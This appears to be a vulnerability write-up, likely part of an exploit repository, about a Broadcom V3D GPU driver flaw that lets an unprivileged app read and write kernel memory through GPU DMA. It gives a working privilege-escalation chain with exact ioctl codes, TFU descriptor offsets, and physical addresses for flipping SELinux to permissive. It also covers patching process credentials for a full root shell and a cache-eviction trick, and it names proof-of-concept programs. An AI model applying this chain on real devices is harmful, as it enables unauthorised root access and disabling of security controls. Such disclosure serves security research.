# The V3D GPU-DMA bug: unprivileged app → arbitrary kernel R/W

## Summary

The Broadcom V3D GEM driver (`brcmv3d.ko`, "Broadcom V3D GEM provider", 4.8.0)
exposes `/dev/dri/card0` as `crw-rw-rw-`, and the stock SELinux policy allows
`untrusted_app` every ioctl on that node (no ioctl whitelist, no neverallow).
One of those ioctls maps a caller-supplied physical address into the GPU with
no validation beyond the GPU's DMA mask. Because the DMA mask covers all of DRAM
(kernel included), any app can make the GPU DMA to/from kernel memory. That is a
full arbitrary-physical read/write primitive reachable with zero privileges.

## The driver ABI

`open("/dev/dri/card0", O_RDWR)` succeeds from an ordinary shell/app.
DRM magic `'d'` (0x64), `DRM_COMMAND_BASE=0x40`. Relevant ioctls:

| ioctl | nr | function | arg |
|---|---|---|---|
| `0xC0186441` | 0x41 | gmem allocate | `{u64 size, u32 flags, ...}` → handle + **physical** offset |
| `0xC0106442` | 0x42 | gmem map | `{u32 handle, ...}` → mmap token |
| `0xC0286443` | 0x43 | **gmem create_ext (wrap external)** ⚠️ | `{u32 phys_lo, phys_hi, size, flags, handle_out, hw_virt_out, ..., u32 fd}` |
| `0x40106449` | 0x49 | **submit_tfu** ⚠️ | `{u32 count, u32 pad, u64 user_ptr→descriptors}` |
| `0x4028644B` | 0x4B | wait_jobs | `{... u32 timeout}` |
| `0x40086409` | 0x09 | gem_close | `{u32 handle}` |

## The bug: `create_ext` trusts a physical address

`v3d_gem_create_ext_ioctl` (confirmed by RE of `brcmv3d.ko`, which ships with
symbols):

```c
// phys from arg; size from arg; dma bound = *dev->dma_mask
if ((flags & 6) == 0 && file_priv) {
    if (phys > 0xFFF && size && dma_bound &&
        (phys + size - 1) <= dma_bound) {
        /* build external GEM object covering [phys, phys+size) */
    }
}
```

The only limit on `phys` is the GPU DMA mask, which spans the whole DRAM
window, kernel RAM included. There is no carveout/kernel check. The `fd` field
need only be a valid open fd (`fget`); it is not cross-checked against `phys`.

**Empirical confirmation (non-destructive):** `create_ext` accepts `phys` from
`0x1000` up to `0x200000000` (16 MB, 1 GB, 2 GB, far outside the GPU carveout at
`GET_MEM_TOTAL = 0x71400000`), returning a GPU VA each time, without touching
memory.

CPU `mmap` of these external objects is blocked (`v3d_gem_mmap_offset_ioctl`
requires page-table fields that `create_ext` never sets → `EPERM`). So the write
primitive is built with the GPU's own DMA engine instead.

## Weaponization: TFU copy = GPU-DMA R/W

The TFU (texture format unit) performs a GPU-side copy between two GPU VAs.
`v3d_submit_tfu_ioctl` takes an array of 272-byte descriptors (max 16). The HW
issue path copies register values straight from the descriptor, so the descriptor
*is* the TFU register block. Key offsets (from `v3d_hw_issue_tfu_job`):

```
descr[8]   (u64) = job id         (> client.max_job_id, else EINVAL; start at 1)
descr[216] = ICFG                 written LAST = trigger. = (RASTER<<18)|(tex_type<<9)
descr[220] = IIA                  input  GPU VA (source)
descr[228] = IIS                  input stride  (row advance bytes = IIS*2)
descr[232] = IOA                  output GPU VA (dest) | (ioa_fmt<<3)
descr[240] = IOS                  = (height<<16)|width
descr[248..260] = COEF0..3        0
```

A bijective 64-byte linear copy (confirmed on-device, no crash):

```
tex_type=16, ioa_fmt=6 (UIF_NO_XOR), width=4, height=4, cpp=4, IIS=8
→ dst[word i] = src[texel i] for i=0..15   (one 64-byte UIF "utile")
```

`height>4` breaks the identity (inter-utile interleaving). One utile = 64 bytes,
independent of bpp.

Allocate the normal (CPU-mapped) BO with write-combining (`flags bit1=2` in
`gmem_allocate`), otherwise the GPU write is invisible to the CPU.

### The primitive

```
create_ext(phys_kernel) -> external BO, GPU VA = hw
READ  kernel:  IIA = ext(phys_kernel),  IOA = normal BO  -> read BO from CPU   (safe)
WRITE kernel:  IIA = normal BO (patch),  IOA = ext(phys_kernel)                (destructive)
```

## From R/W to root

Kernel Image physical base = `0x40008000` (DRAM base `0x40000000`; `nokaslr`), so
`phys = 0x40008000 + file_offset` and all static offsets are stable.

- `selinux_enforcing`: file offset `0x1568ca0` → phys `0x41570ca0`. A 64-byte
  read-modify-write (change 4 bytes) flips Enforcing → Permissive.
- `init_task` → walk `task.tasks` (`+0x2E8`), match a unique `comm` (`+0x5B0`, set
  via `prctl(PR_SET_NAME)`), read `task.cred` (`+0x5A8`), then RMW the `cred`:
  `uid..fsgid` (`+0x04..+0x20`) = 0 and `cap_*` (`+0x28..+0x48`) = `CAP_FULL_SET`
  (`0x3fffffffff`).

VA→phys for following kernel pointers (bit 38 discriminates):
```
linear map (0xffffffc0..):  phys = (VA & 0x3FFFFFFFFF) + 0x40000000
kernel image (0xffffff80..): phys = VA - 0xffffff7fc8200000
```

### The cache-coherency trap (important)

TFU writes land in physical RAM via GPU DMA, but the CPU reads `cred` from its
cache. Cache line 0 of the cred (uid/caps at `+0x00..+0x3f`) happens to be
coherent, so `getuid()` returns 0 in-process, but line 1 (`cap_bset`,
`cap_ambient` at `+0x40..`) stays stale, so an `execve` inherits the old bounding
set and you get a "half root" shell. Fix: before `execve`, thrash the cache
(malloc ~24 MB, two R/W passes at stride 64) to evict the cred; the re-read then
sees the full capability set. (`no_new_privs=0` here, so legacy-root at execve
grants the caps.)

## Files

- `poc/v3d/wrapmap.c`: safe prober (accept-map, no kernel touch).
- `poc/v3d/tfuread.c` / `tfuwrite.c`: the GPU-DMA read/write primitives.
- `poc/v3d/credpatch.c`: full chain: `credpatch go` (patch+verify),
  `credpatch go sh` (root shell), `credpatch go -c '<cmd>'`.

All volatile: a reboot (verified, locked boot) restores stock. Persistence is a
separate vector; see [02-persistence.md](02-persistence.md).
